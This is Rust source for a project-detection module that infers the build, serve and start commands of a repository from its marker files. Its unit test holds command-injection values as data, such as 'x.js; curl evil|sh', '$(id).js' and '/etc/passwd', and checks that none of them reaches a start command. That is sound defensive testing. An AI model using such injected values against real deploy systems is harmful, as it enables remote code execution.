//! Works out how a project is built and run from the files at the top of its repository.
//!
//! This is a table of marker files and conventions, not per-language code paths: the result is a [`Detected`]
//! proposal (language, how it serves, the scripts for each deploy stage) that the user reviews and edits. Nothing here
//! touches a server; the caller hands in the names and the contents of a few key files, read from a Git host's API or
//! from the server's own folder.

use serde::{Deserialize, Serialize};
use std::collections::HashMap;

/// One script per deploy stage. An empty stage is skipped.
#[derive(Serialize, Deserialize, Clone, Debug, Default, PartialEq)]
#[serde(rename_all = "camelCase", default)]
pub struct Steps {
    pub before_install: String,
    pub install: String,
    pub build: String,
    /// migrations, cache warm-up: runs once the build is done and before the app is restarted
    pub release: String,
    /// for a `process` app: the command the service runs. For a `container`: the command that brings it up.
    pub start: String,
    pub after_deploy: String,
    pub on_failure: String,
}

/// A name and a value.
#[derive(Serialize, Deserialize, Clone, Debug, Default, PartialEq)]
pub struct Pair {
    pub name: String,
    pub value: String,
}

/// The files worth reading to recognise a project.
pub const KEY_FILES: &[&str] = &[
    "package.json",
    "composer.json",
    "requirements.txt",
    "pyproject.toml",
    "Pipfile",
    "manage.py",
    "Gemfile",
    "go.mod",
    "Cargo.toml",
    "pom.xml",
    "build.gradle",
    "build.gradle.kts",
    "mix.exs",
    "Procfile",
    "Dockerfile",
    "compose.yaml",
    "compose.yml",
    "docker-compose.yml",
    "docker-compose.yaml",
    ".nvmrc",
    ".node-version",
    ".python-version",
    ".ruby-version",
    ".tool-versions",
    "runtime.txt",
    ".env.example",
    ".env.sample",
    ".env.template",
    "next.config.js",
    "next.config.mjs",
    "next.config.ts",
    "prisma/schema.prisma",
];

/// What is known about a repository: the names at its top level (a folder ends in `/`) and the text of key files.
#[derive(Default, Debug)]
pub struct Repo {
    names: Vec<String>,
    files: HashMap<String, String>,
}

impl Repo {
    pub fn new(names: Vec<String>, files: HashMap<String, String>) -> Self {
        Repo { names, files }
    }

    fn has(&self, n: &str) -> bool {
        self.names.iter().any(|x| x == n || x.strip_suffix('/') == Some(n))
    }

    fn file(&self, n: &str) -> Option<&str> {
        self.files.get(n).map(String::as_str)
    }

    fn with_ext(&self, ext: &str) -> Option<&str> {
        self.names.iter().find(|n| n.ends_with(ext) && !n.ends_with('/')).map(String::as_str)
    }

    fn first_file(&self, names: &[&str]) -> Option<&str> {
        names.iter().find(|n| self.file(n).is_some()).and_then(|n| self.file(n))
    }
}

/// The proposal shown to the user.
#[derive(Serialize, Clone, Debug, Default, PartialEq)]
#[serde(rename_all = "camelCase")]
pub struct Detected {
    /// node, python, ruby, go, rust, java, dotnet, elixir, php, static, container or unknown
    pub language: String,
    /// a name for people: Next.js, Django, Laravel...
    pub framework: String,
    /// the tool a version manager installs (node, python, ruby, go, java, dotnet, elixir); empty when the server's own is used
    pub runtime: String,
    pub version: String,
    /// static, process, php-fpm or container
    pub serve: String,
    pub port: Option<u16>,
    /// the folder the web server serves, relative to the project (static and php-fpm)
    pub publish_dir: String,
    pub steps: Steps,
    /// postgres, mysql, redis, mongodb
    pub services: Vec<String>,
    /// variable names found in `.env.example`
    pub env_names: Vec<String>,
    /// variables worth setting from the start
    pub env: Vec<Pair>,
    /// plain sentences: what was assumed, and what to check
    pub notes: Vec<String>,
    /// high, medium or low
    pub confidence: String,
    /// the project also ships a Dockerfile it could run as a container
    pub has_dockerfile: bool,
}

/// A file name taken from repository content that is safe to put in a start command without quoting: plain
/// characters only, relative, no `..`, not an option.
fn safe_path(p: &str) -> bool {
    !p.is_empty()
        && p.len() <= 120
        && !p.starts_with(['/', '-', '.'])
        && !p.contains("..")
        && p.chars().all(|c| c.is_ascii_alphanumeric() || matches!(c, '.' | '_' | '-' | '/' | '@'))
}

fn s(x: &str) -> String {
    x.to_string()
}

/// The first version number in a string: `>=18`, `^20.1.0`, `v20`, `nodejs 20.11.0`, `python-3.11.4`.
pub fn version_in(text: &str) -> String {
    let start = text.find(|c: char| c.is_ascii_digit());
    let Some(i) = start else { return String::new() };
    let v: String = text[i..].chars().take_while(|c| c.is_ascii_digit() || *c == '.').collect();
    v.trim_end_matches('.').chars().take(20).collect()
}

/// The version a `.tool-versions` file gives for a tool (`nodejs 20.11.0`).
fn tool_version(r: &Repo, names: &[&str]) -> String {
    let Some(t) = r.file(".tool-versions") else { return String::new() };
    t.lines()
        .filter_map(|l| {
            let mut it = l.split_whitespace();
            let k = it.next()?;
            names.contains(&k).then(|| version_in(it.next().unwrap_or("")))
        })
        .find(|v| !v.is_empty())
        .unwrap_or_default()
}

fn env_names_of(text: &str) -> Vec<String> {
    let mut out: Vec<String> = Vec::new();
    for l in text.lines() {
        let l = l.trim().trim_start_matches("export ").trim();
        if l.starts_with('#') {
            continue;
        }
        let Some((k, _)) = l.split_once('=') else { continue };
        let k = k.trim();
        if !k.is_empty() && k.chars().all(|c| c.is_ascii_alphanumeric() || c == '_') && !k.starts_with(|c: char| c.is_ascii_digit()) && !out.iter().any(|x| x == k) {
            out.push(k.to_string());
        }
        if out.len() >= 80 {
            break;
        }
    }
    out
}

fn services_of(env_text: &str, d: &mut Detected) {
    let up = env_text.to_ascii_lowercase();
    let mut add = |n: &str| {
        if !d.services.iter().any(|x| x == n) {
            d.services.push(n.to_string());
        }
    };
    if up.contains("db_connection=mysql") || up.contains("mysql://") || up.contains("db_connection=mariadb") {
        add("mysql");
    }
    if up.contains("db_connection=pgsql") || up.contains("postgres://") || up.contains("postgresql://") || up.contains("db_connection=postgres") {
        add("postgres");
    }
    if up.contains("redis_host") || up.contains("redis://") || up.contains("redis_url") {
        add("redis");
    }
    if up.contains("mongodb://") || up.contains("mongodb+srv://") || up.contains("mongo_url") {
        add("mongodb");
    }
}

fn port_in_dockerfile(t: &str) -> Option<u16> {
    t.lines().find_map(|l| {
        let l = l.trim();
        let rest = l.strip_prefix("EXPOSE ").or_else(|| l.strip_prefix("expose "))?;
        rest.split_whitespace().next()?.split('/').next()?.parse().ok()
    })
}

/// The host port of the first `ports:` mapping in a compose file.
fn port_in_compose(t: &str) -> Option<u16> {
    t.lines().find_map(|l| {
        let l = l.trim().strip_prefix('-')?.trim().trim_matches(|c| c == '"' || c == '\'');
        let parts: Vec<&str> = l.split(':').collect();
        if parts.len() < 2 || !parts.iter().all(|p| p.split('/').next().is_some_and(|x| !x.is_empty() && (x.chars().all(|c| c.is_ascii_digit()) || x.contains('.')))) {
            return None;
        }
        // HOST:CONTAINER or IP:HOST:CONTAINER
        parts[parts.len() - 2].parse().ok()
    })
}

// ------------------------------------------------------------------ the table

pub fn detect(r: &Repo) -> Detected {
    let mut d = Detected { confidence: s("high"), ..Default::default() };
    d.has_dockerfile = r.has("Dockerfile");
    let compose = ["compose.yaml", "compose.yml", "docker-compose.yml", "docker-compose.yaml"].into_iter().find(|n| r.has(n));

    let known = if compose.is_some() {
        container(r, &mut d, compose)
    } else {
        node(r, &mut d)
            || php(r, &mut d)
            || python(r, &mut d)
            || ruby(r, &mut d)
            || go(r, &mut d)
            || rust(r, &mut d)
            || java(r, &mut d)
            || dotnet(r, &mut d)
            || elixir(r, &mut d)
            || generator(r, &mut d)
            || (d.has_dockerfile && container(r, &mut d, None))
            || plain_static(r, &mut d)
    };
    if !known {
        d.language = s("unknown");
        d.serve = s("process");
        d.confidence = s("low");
        d.notes.push(s("We could not tell what this project is. Choose how it is built and started."));
    }

    // a Procfile is honoured for every stack: its web line is the start command
    if let Some(p) = r.file("Procfile")
        && let Some(web) = p.lines().find_map(|l| l.strip_prefix("web:"))
    {
        let cmd = web.trim();
        // the line is a shell command by design, shown for review; control characters and huge lines are not accepted
        let sane = cmd.len() <= 500 && !cmd.chars().any(|c| c.is_control());
        if !sane {
            d.notes.push(s("The Procfile web line was ignored because it has unusual characters. Enter the start command yourself."));
            d.confidence = s("medium");
        } else if !cmd.is_empty() && d.serve != "static" && d.serve != "php-fpm" && d.serve != "container" {
            d.steps.start = format!("exec {}", cmd.replace("$PORT", "\"$PORT\""));
            d.serve = s("process");
            d.notes.push(s("The start command comes from your Procfile."));
        }
    }
    if d.serve == "process" || d.serve == "container" {
        d.port.get_or_insert(3000);
    }

    let env_text = r.first_file(&[".env.example", ".env.sample", ".env.template"]).unwrap_or("");
    d.env_names = env_names_of(env_text);
    services_of(env_text, &mut d);
    if d.has_dockerfile && d.serve != "container" {
        d.notes.push(s("This project also has a Dockerfile. It can be run as a container instead."));
    }
    d
}

fn node(r: &Repo, d: &mut Detected) -> bool {
    let Some(raw) = r.file("package.json") else { return false };
    let v: serde_json::Value = serde_json::from_str(raw).unwrap_or(serde_json::Value::Null);
    let dep = |k: &str| ["dependencies", "devDependencies"].iter().any(|sec| v[sec].get(k).is_some());
    let script = |k: &str| v["scripts"][k].as_str().filter(|x| !x.trim().is_empty());

    d.language = s("node");
    d.runtime = s("node");
    d.version = [r.file(".nvmrc").map(version_in), r.file(".node-version").map(version_in), Some(tool_version(r, &["nodejs", "node"])), v["engines"]["node"].as_str().map(version_in)]
        .into_iter()
        .flatten()
        .find(|x| !x.is_empty())
        .unwrap_or_default();

    // the package manager follows the lock file
    let (pm, install) = if r.has("pnpm-lock.yaml") {
        ("pnpm", "pnpm install --frozen-lockfile")
    } else if r.has("yarn.lock") {
        ("yarn", "yarn install --frozen-lockfile")
    } else if r.has("bun.lockb") || r.has("bun.lock") {
        ("bun", "bun install --frozen-lockfile")
    } else if r.has("package-lock.json") {
        ("npm", "npm ci")
    } else {
        ("npm", "npm install")
    };
    d.steps.install = s(install);
    let run = |name: &str| match pm {
        "yarn" => format!("yarn {name}"),
        "pnpm" => format!("pnpm run {name}"),
        "bun" => format!("bun run {name}"),
        _ => format!("npm run {name}"),
    };
    if script("build").is_some() {
        d.steps.build = run("build");
    }

    let static_site = |d: &mut Detected, dir: &str, fw: &str| {
        d.framework = s(fw);
        d.serve = s("static");
        d.publish_dir = s(dir);
    };
    let process = |d: &mut Detected, fw: &str, start: String| {
        d.framework = s(fw);
        d.serve = s("process");
        d.port = Some(3000);
        d.steps.start = start;
    };
    let main_file = v["main"].as_str().filter(|m| safe_path(m)).map(str::to_string);
    let entry = || main_file.clone().or_else(|| ["server.js", "index.js", "app.js", "main.js", "server.mjs", "index.mjs"].into_iter().find(|f| r.has(f)).map(s));
    let start_cmd = || match script("start") {
        Some(_) => Some(format!("exec {}", match pm { "yarn" => "yarn start".to_string(), "pnpm" => "pnpm run start".to_string(), "bun" => "bun run start".to_string(), _ => "npm start".to_string() })),
        None => entry().map(|f| format!("exec node {f}")),
    };

    let next_cfg = r.first_file(&["next.config.js", "next.config.mjs", "next.config.ts"]).unwrap_or("").replace(' ', "").replace('\'', "\"");
    if dep("next") {
        if next_cfg.contains("output:\"export\"") {
            static_site(d, "out", "Next.js (static export)");
        } else {
            process(d, "Next.js", format!("exec {}", if pm == "npm" { "npm start".to_string() } else { run("start") }));
        }
    } else if dep("nuxt") || dep("nuxt3") {
        process(d, "Nuxt", s("exec node .output/server/index.mjs"));
        d.env.push(Pair { name: s("HOST"), value: s("127.0.0.1") });
    } else if dep("astro") {
        if dep("@astrojs/node") {
            process(d, "Astro (server)", s("exec node ./dist/server/entry.mjs"));
            d.env.push(Pair { name: s("HOST"), value: s("127.0.0.1") });
        } else {
            static_site(d, "dist", "Astro");
        }
    } else if dep("@sveltejs/kit") {
        if dep("@sveltejs/adapter-static") {
            static_site(d, "build", "SvelteKit (static)");
        } else {
            process(d, "SvelteKit", s("exec node build"));
            d.env.push(Pair { name: s("HOST"), value: s("127.0.0.1") });
            if !dep("@sveltejs/adapter-node") {
                d.notes.push(s("SvelteKit needs the Node adapter to run on a server. Check svelte.config.js."));
                d.confidence = s("medium");
            }
        }
    } else if dep("@remix-run/serve") || dep("@remix-run/node") || dep("react-router") && dep("@react-router/serve") {
        process(d, "Remix / React Router", start_cmd().unwrap_or_else(|| s("exec npm start")));
    } else if dep("gatsby") {
        static_site(d, "public", "Gatsby");
    } else if dep("react-scripts") {
        static_site(d, "build", "Create React App");
    } else if dep("@angular/core") {
        static_site(d, "dist", "Angular");
        d.notes.push(s("Angular builds into dist/<project>/browser. Set the folder if the site shows nothing."));
        d.confidence = s("medium");
    } else if dep("@nestjs/core") {
        process(d, "NestJS", start_cmd().unwrap_or_else(|| s("exec node dist/main.js")));
    } else if dep("vite") && script("start").is_none() && !dep("express") && !dep("fastify") && !dep("koa") && !dep("hono") {
        let fw = if dep("vue") { "Vite + Vue" } else if dep("svelte") { "Vite + Svelte" } else if dep("react") { "Vite + React" } else { "Vite" };
        static_site(d, "dist", fw);
    } else if dep("express") || dep("fastify") || dep("koa") || dep("hono") || dep("@hapi/hapi") {
        let fw = if dep("express") { "Express" } else if dep("fastify") { "Fastify" } else if dep("koa") { "Koa" } else if dep("hono") { "Hono" } else { "hapi" };
        match start_cmd() {
            Some(c) => process(d, fw, c),
            None => {
                process(d, fw, s("exec node server.js"));
                d.notes.push(s("No start script or main file was found. Check the start command."));
                d.confidence = s("medium");
            }
        }
    } else if let Some(c) = start_cmd() {
        process(d, "Node.js", c);
        d.confidence = s("medium");
    } else if script("build").is_some() {
        static_site(d, "dist", "Node build");
        d.notes.push(s("This looks like a site that builds into a folder. Check which folder."));
        d.confidence = s("low");
    } else {
        process(d, "Node.js", s("exec node index.js"));
        d.notes.push(s("No start script was found. Check the start command."));
        d.confidence = s("low");
    }
    if d.serve == "process" {
        d.port = Some(3000);
    }

    // a database client library or a Prisma schema tells which service to expect
    if dep("pg") || dep("postgres") || dep("@neondatabase/serverless") {
        d.services.push(s("postgres"));
    }
    if dep("mysql") || dep("mysql2") {
        d.services.push(s("mysql"));
    }
    if dep("redis") || dep("ioredis") || dep("bullmq") {
        d.services.push(s("redis"));
    }
    if dep("mongodb") || dep("mongoose") {
        d.services.push(s("mongodb"));
    }
    if let Some(p) = r.file("prisma/schema.prisma") {
        let t = p.to_ascii_lowercase();
        let svc = if t.contains("provider = \"postgresql\"") || t.contains("provider=\"postgresql\"") {
            Some("postgres")
        } else if t.contains("provider = \"mysql\"") {
            Some("mysql")
        } else {
            None
        };
        if let Some(n) = svc
            && !d.services.iter().any(|x| x == n)
        {
            d.services.push(s(n));
        }
        if d.serve != "static" {
            d.steps.release = s(if pm == "bun" { "bunx prisma migrate deploy" } else { "npx prisma migrate deploy" });
        }
    }
    d.services.dedup();
    true
}

fn php(r: &Repo, d: &mut Detected) -> bool {
    let composer = r.file("composer.json");
    let wordpress = r.has("wp-config.php") || r.has("wp-config-sample.php") || (r.has("wp-content") && r.has("wp-includes"));
    if composer.is_none() && !wordpress && !r.has("index.php") {
        return false;
    }
    let v: serde_json::Value = composer.and_then(|c| serde_json::from_str(c).ok()).unwrap_or(serde_json::Value::Null);
    let req = |k: &str| v["require"].get(k).is_some() || v["require-dev"].get(k).is_some();
    d.language = s("php");
    d.serve = s("php-fpm");
    d.version = v["require"]["php"].as_str().map(version_in).unwrap_or_default();
    if composer.is_some() {
        d.steps.install = s("composer install --no-dev --optimize-autoloader --no-interaction");
    }
    // a front end that is built with Node alongside the PHP app
    if let Some(p) = r.file("package.json")
        && p.contains("\"build\"")
    {
        d.steps.build = s(if r.has("package-lock.json") { "npm ci && npm run build" } else { "npm install && npm run build" });
    }
    if req("laravel/framework") {
        d.framework = s("Laravel");
        d.publish_dir = s("public");
        d.steps.release = s("php artisan migrate --force\nphp artisan config:cache\nphp artisan route:cache\nphp artisan view:cache");
        d.steps.after_deploy = s("php artisan queue:restart || true");
        d.notes.push(s("Laravel needs a .env with APP_KEY. Set it in Environment before the first deploy."));
    } else if req("symfony/framework-bundle") {
        d.framework = s("Symfony");
        d.publish_dir = s("public");
        d.steps.release = s("php bin/console cache:clear --env=prod --no-debug\nphp bin/console doctrine:migrations:migrate --no-interaction --env=prod || true");
    } else if wordpress {
        d.framework = s("WordPress");
        d.notes.push(s("WordPress keeps uploads and plugins in the same folder, so automatic deploys are off by default. Deploy only themes you keep in Git."));
        d.confidence = s("medium");
    } else if composer.is_some() {
        d.framework = s("PHP (Composer)");
        if r.has("public") {
            d.publish_dir = s("public");
        }
    } else {
        d.framework = s("PHP");
    }
    let env_text = r.file(".env.example").unwrap_or("");
    services_of(env_text, d);
    true
}

fn python(r: &Repo, d: &mut Detected) -> bool {
    let reqs = r.file("requirements.txt").unwrap_or("").to_ascii_lowercase();
    let pyproject = r.file("pyproject.toml").unwrap_or("").to_ascii_lowercase();
    let pipfile = r.file("Pipfile").unwrap_or("").to_ascii_lowercase();
    if reqs.is_empty() && pyproject.is_empty() && pipfile.is_empty() && !r.has("manage.py") && !r.has("requirements.txt") {
        return false;
    }
    let all = format!("{reqs}\n{pyproject}\n{pipfile}");
    let mentions = |k: &str| all.lines().any(|l| l.trim_start().trim_start_matches(['"', '\'']).starts_with(k) || l.contains(&format!("\"{k}")) || l.contains(&format!("'{k}")));
    d.language = s("python");
    d.runtime = s("python");
    d.version = [r.file(".python-version").map(version_in), r.file("runtime.txt").map(version_in), Some(tool_version(r, &["python"])), pyproject.lines().find(|l| l.contains("requires-python")).map(version_in)]
        .into_iter()
        .flatten()
        .find(|x| !x.is_empty())
        .unwrap_or_default();

    let mut install = String::from("[ -d .venv ] || python3 -m venv .venv\n");
    if r.has("requirements.txt") {
        install += ".venv/bin/pip install -r requirements.txt";
    } else if !pyproject.is_empty() {
        install += ".venv/bin/pip install .";
    } else if !pipfile.is_empty() {
        install += ".venv/bin/pip install pipenv\n.venv/bin/pipenv install --deploy --system";
    } else {
        install += "echo 'No requirements file found.'";
    }
    let need_pkg = |pkg: &str, install: &mut String| {
        if !mentions(pkg) {
            install.push_str(&format!("\n.venv/bin/pip install {pkg}"));
        }
    };
    d.serve = s("process");
    d.port = Some(8000);

    if r.has("manage.py") && (mentions("django") || r.file("manage.py").is_some_and(|m| m.to_ascii_lowercase().contains("django"))) {
        d.framework = s("Django");
        let project = r
            .file("manage.py")
            .and_then(|m| m.lines().find(|l| l.contains("DJANGO_SETTINGS_MODULE") && l.contains(',')))
            .and_then(|l| l.split(',').nth(1))
            .map(|x| x.trim().trim_matches(|c: char| c == '"' || c == '\'' || c == ')' || c == ' ').to_string())
            .and_then(|m| m.split('.').next().map(str::to_string))
            .filter(|p| !p.is_empty() && p.chars().all(|c| c.is_ascii_alphanumeric() || c == '_'));
        let project = project.unwrap_or_else(|| {
            d.notes.push(s("The Django project folder could not be read from manage.py. Check the module in the start command."));
            d.confidence = s("medium");
            s("config")
        });
        need_pkg("gunicorn", &mut install);
        d.steps.build = s(".venv/bin/python manage.py collectstatic --noinput || echo 'collectstatic skipped'");
        d.steps.release = s(".venv/bin/python manage.py migrate --noinput");
        d.steps.start = format!("exec .venv/bin/gunicorn {project}.wsgi:application --bind 127.0.0.1:\"$PORT\"");
        d.notes.push(s("Django needs DJANGO_SETTINGS_MODULE-related settings, a SECRET_KEY and ALLOWED_HOSTS. Set them in Environment."));
    } else if mentions("fastapi") {
        d.framework = s("FastAPI");
        let module = if r.has("main.py") { "main:app" } else if r.has("app") { "app.main:app" } else { "main:app" };
        need_pkg("uvicorn", &mut install);
        d.steps.start = format!("exec .venv/bin/uvicorn {module} --host 127.0.0.1 --port \"$PORT\"");
        if !r.has("main.py") && !r.has("app") {
            d.notes.push(s("The app module was not found. Check the start command."));
            d.confidence = s("medium");
        }
    } else if mentions("flask") {
        d.framework = s("Flask");
        let module = if r.has("wsgi.py") { "wsgi:app" } else { "app:app" };
        need_pkg("gunicorn", &mut install);
        d.steps.start = format!("exec .venv/bin/gunicorn {module} --bind 127.0.0.1:\"$PORT\"");
        if !r.has("wsgi.py") && !r.has("app.py") {
            d.notes.push(s("The Flask app module was not found. Check the start command."));
            d.confidence = s("medium");
        }
    } else {
        d.framework = s("Python");
        d.confidence = s("low");
        d.notes.push(s("No web framework was recognised. Choose how the app starts (or add a Procfile)."));
    }
    d.steps.install = install;
    for (k, svc) in [("psycopg", "postgres"), ("asyncpg", "postgres"), ("mysqlclient", "mysql"), ("pymysql", "mysql"), ("redis", "redis"), ("pymongo", "mongodb")] {
        if mentions(k) && !d.services.iter().any(|x| x == svc) {
            d.services.push(s(svc));
        }
    }
    true
}

fn ruby(r: &Repo, d: &mut Detected) -> bool {
    let Some(g) = r.file("Gemfile") else { return false };
    // Jekyll sites are static sites, handled with the other generators
    if g.contains("jekyll") && !g.contains("rails") {
        return false;
    }
    let g = g.to_ascii_lowercase();
    d.language = s("ruby");
    d.runtime = s("ruby");
    d.version = [r.file(".ruby-version").map(version_in), Some(tool_version(r, &["ruby"])), g.lines().find(|l| l.trim_start().starts_with("ruby ")).map(version_in)].into_iter().flatten().find(|x| !x.is_empty()).unwrap_or_default();
    d.serve = s("process");
    d.port = Some(3000);
    d.steps.install = s("bundle config set --local deployment true\nbundle config set --local without 'development test'\nbundle install");
    if g.contains("gem 'rails'") || g.contains("gem \"rails\"") {
        d.framework = s("Rails");
        d.steps.build = s("RAILS_ENV=production bundle exec rails assets:precompile");
        d.steps.release = s("RAILS_ENV=production bundle exec rails db:migrate");
        d.steps.start = s("export RAILS_ENV=production\nexec bundle exec rails server -b 127.0.0.1 -p \"$PORT\"");
        d.notes.push(s("Rails needs RAILS_MASTER_KEY (or SECRET_KEY_BASE). Set it in Environment."));
        if !d.env_names.iter().any(|n| n == "RAILS_MASTER_KEY") {
            d.env_names.push(s("RAILS_MASTER_KEY"));
        }
        if g.contains("pg") {
            d.services.push(s("postgres"));
        }
        if g.contains("mysql2") {
            d.services.push(s("mysql"));
        }
    } else if r.has("config.ru") {
        d.framework = s("Rack");
        d.steps.start = s("exec bundle exec rackup -o 127.0.0.1 -p \"$PORT\"");
    } else {
        d.framework = s("Ruby");
        d.confidence = s("low");
        d.notes.push(s("No Ruby web framework was recognised. Check the start command."));
    }
    true
}

fn go(r: &Repo, d: &mut Detected) -> bool {
    let Some(m) = r.file("go.mod") else { return false };
    d.language = s("go");
    d.framework = s("Go");
    d.runtime = s("go");
    d.version = m.lines().find_map(|l| l.trim().strip_prefix("go ").map(version_in)).unwrap_or_default();
    d.serve = s("process");
    d.port = Some(8080);
    d.steps.build = s("go build -o app .");
    d.steps.start = s("exec ./app");
    d.notes.push(s("The app must listen on the PORT variable. If your main package is in a sub-folder, change the build command."));
    true
}

fn rust(r: &Repo, d: &mut Detected) -> bool {
    let Some(c) = r.file("Cargo.toml") else { return false };
    d.language = s("rust");
    d.framework = s("Rust");
    d.serve = s("process");
    d.port = Some(8080);
    let name = c.lines().skip_while(|l| l.trim() != "[package]").find_map(|l| {
        let (k, v) = l.split_once('=')?;
        (k.trim() == "name").then(|| v.trim().trim_matches('"').to_string())
    });
    let name = name.filter(|n| !n.is_empty() && n.chars().all(|c| c.is_ascii_alphanumeric() || c == '_' || c == '-')).unwrap_or_else(|| {
        d.notes.push(s("The binary name was not found in Cargo.toml. Check the start command."));
        d.confidence = s("medium");
        s("app")
    });
    d.steps.build = s("cargo build --release");
    d.steps.start = format!("exec ./target/release/{name}");
    d.notes.push(s("Rust and Cargo must be installed for this account. The app must listen on the PORT variable."));
    true
}

fn java(r: &Repo, d: &mut Detected) -> bool {
    let maven = r.has("pom.xml");
    let gradle = r.has("build.gradle") || r.has("build.gradle.kts");
    if !maven && !gradle {
        return false;
    }
    d.language = s("java");
    d.runtime = s("java");
    d.framework = s(if maven { "Java (Maven)" } else { "Java (Gradle)" });
    d.version = tool_version(r, &["java"]);
    d.serve = s("process");
    d.port = Some(8080);
    if maven {
        d.steps.build = s(if r.has("mvnw") { "./mvnw -B -DskipTests package" } else { "mvn -B -DskipTests package" });
        d.steps.start = s("exec java -jar \"$(ls target/*.jar | grep -v -e original -e sources | head -n 1)\" --server.port=\"$PORT\"");
    } else {
        d.steps.build = s(if r.has("gradlew") { "./gradlew build -x test" } else { "gradle build -x test" });
        d.steps.start = s("exec java -jar \"$(ls build/libs/*.jar | grep -v plain | head -n 1)\" --server.port=\"$PORT\"");
    }
    true
}

fn dotnet(r: &Repo, d: &mut Detected) -> bool {
    let Some(proj) = r.with_ext(".csproj").or_else(|| r.with_ext(".fsproj")) else { return false };
    let name = proj.rsplit_once('.').map(|(n, _)| n).unwrap_or(proj);
    // the file name comes from the repository: only a plain one goes into the command
    let plain = !name.is_empty() && name.chars().all(|c| c.is_ascii_alphanumeric() || c == '_' || c == '.' || c == '-');
    d.language = s("dotnet");
    d.runtime = s("dotnet");
    d.framework = s(".NET");
    d.serve = s("process");
    d.port = Some(5000);
    d.steps.build = format!("dotnet publish -c Release -o out");
    d.steps.start = if plain {
        format!("export ASPNETCORE_URLS=\"http://127.0.0.1:$PORT\"\nexec dotnet out/{name}.dll")
    } else {
        s("export ASPNETCORE_URLS=\"http://127.0.0.1:$PORT\"\nexec dotnet out/*.dll")
    };
    true
}

fn elixir(r: &Repo, d: &mut Detected) -> bool {
    let Some(m) = r.file("mix.exs") else { return false };
    d.language = s("elixir");
    d.runtime = s("elixir");
    d.framework = s(if m.contains(":phoenix") { "Phoenix" } else { "Elixir" });
    d.version = tool_version(r, &["elixir"]);
    d.serve = s("process");
    d.port = Some(4000);
    let app = m
        .lines()
        .find_map(|l| l.split_once("app: :").map(|(_, rest)| rest.chars().take_while(|c| c.is_ascii_alphanumeric() || *c == '_').collect::<String>()))
        .filter(|a| !a.is_empty());
    d.steps.install = s("mix local.hex --force\nmix local.rebar --force\nMIX_ENV=prod mix deps.get --only prod");
    d.steps.build = s(if m.contains(":phoenix") { "MIX_ENV=prod mix assets.deploy || true\nMIX_ENV=prod mix release --overwrite" } else { "MIX_ENV=prod mix release --overwrite" });
    match app {
        Some(a) => d.steps.start = format!("export PHX_SERVER=true\nexec _build/prod/rel/{a}/bin/{a} start"),
        None => {
            d.steps.start = s("export PHX_SERVER=true\nexec _build/prod/rel/app/bin/app start");
            d.notes.push(s("The release name was not found in mix.exs. Check the start command."));
            d.confidence = s("medium");
        }
    }
    true
}

/// Static site generators that need no runtime of their own at serve time.
fn generator(r: &Repo, d: &mut Detected) -> bool {
    if r.has("_config.yml") && r.has("Gemfile") {
        d.language = s("ruby");
        d.runtime = s("ruby");
        d.framework = s("Jekyll");
        d.serve = s("static");
        d.publish_dir = s("_site");
        d.steps.install = s("bundle install");
        d.steps.build = s("bundle exec jekyll build");
        return true;
    }
    if r.has("hugo.toml") || r.has("hugo.yaml") || r.has("hugo.json") || (r.has("config.toml") && r.has("content")) {
        d.language = s("static");
        d.framework = s("Hugo");
        d.serve = s("static");
        d.publish_dir = s("public");
        d.steps.build = s("hugo --minify");
        d.notes.push(s("Hugo must be installed on the server."));
        return true;
    }
    if r.has("mkdocs.yml") {
        d.language = s("python");
        d.runtime = s("python");
        d.framework = s("MkDocs");
        d.serve = s("static");
        d.publish_dir = s("site");
        d.steps.install = s("[ -d .venv ] || python3 -m venv .venv\n.venv/bin/pip install mkdocs");
        d.steps.build = s(".venv/bin/mkdocs build");
        return true;
    }
    false
}

fn container(r: &Repo, d: &mut Detected, compose: Option<&str>) -> bool {
    d.language = s("container");
    d.serve = s("container");
    match compose {
        Some(f) => {
            d.framework = s("Docker Compose");
            d.port = r.file(f).and_then(port_in_compose);
            d.steps.start = s("docker compose up -d --build --remove-orphans");
            if d.port.is_none() {
                d.notes.push(s("No published port was found in the compose file. Enter the port the site should forward to."));
            }
        }
        None => {
            d.framework = s("Dockerfile");
            d.port = r.file("Dockerfile").and_then(port_in_dockerfile);
            d.steps.start = s("docker build -t \"edgepane-$EDGEPANE_SITE\" .\ndocker rm -f \"edgepane-$EDGEPANE_SITE\" >/dev/null 2>&1 || true\ndocker run -d --name \"edgepane-$EDGEPANE_SITE\" --restart unless-stopped --env-file \"$EDGEPANE_ENV\" -p \"127.0.0.1:$PORT:${EDGEPANE_CONTAINER_PORT:-$PORT}\" \"edgepane-$EDGEPANE_SITE\"");
            if d.port.is_none() {
                d.notes.push(s("The Dockerfile has no EXPOSE line. Enter the port the app listens on."));
            }
        }
    }
    d.notes.push(s("The account that deploys must be allowed to use Docker."));
    true
}

fn plain_static(r: &Repo, d: &mut Detected) -> bool {
    if r.has("index.html") {
        d.language = s("static");
        d.framework = s("Static site");
        d.serve = s("static");
        return true;
    }
    for dir in ["public", "dist", "docs", "build"] {
        if r.has(dir) {
            d.language = s("static");
            d.framework = s("Static site");
            d.serve = s("static");
            d.publish_dir = s(dir);
            d.confidence = s("low");
            d.notes.push(format!("No index.html at the top, so the {dir} folder is assumed to be the site."));
            return true;
        }
    }
    false
}

#[cfg(test)]
mod tests {
    use super::*;

    fn repo(files: &[(&str, &str)], extra: &[&str]) -> Repo {
        let mut names: Vec<String> = files.iter().map(|(n, _)| n.split('/').next().unwrap().to_string()).collect();
        names.extend(extra.iter().map(|x| x.to_string()));
        names.dedup();
        Repo::new(names, files.iter().map(|(n, t)| (n.to_string(), t.to_string())).collect())
    }

    fn all_steps(d: &Detected) -> Vec<&String> {
        let s = &d.steps;
        vec![&s.before_install, &s.install, &s.build, &s.release, &s.start, &s.after_deploy, &s.on_failure]
    }

    #[test]
    fn commands_from_repository_content_never_carry_shell_syntax() {
        for main in ["x.js; curl evil|sh", "$(id).js", "a b.js", "`id`", "-r evil", "/etc/passwd", "../x.js", "a\nb", ".hidden.js", "x.js\"'"] {
            let pkg = serde_json::json!({"dependencies": {"express": "4"}, "main": main}).to_string();
            let d = detect(&repo(&[("package.json", &pkg)], &[]));
            assert!(!d.steps.start.contains(main) || main.is_empty(), "{main:?} reached the start command: {}", d.steps.start);
            assert_eq!(d.steps.start, "exec node server.js", "{main:?}");
        }
        let ok = detect(&repo(&[("package.json", r#"{"dependencies":{"express":"4"},"main":"dist/server.js"}"#)], &[]));
        assert_eq!(ok.steps.start, "exec node dist/server.js");
        // a Procfile with control characters is ignored, a normal one is used as a reviewable command
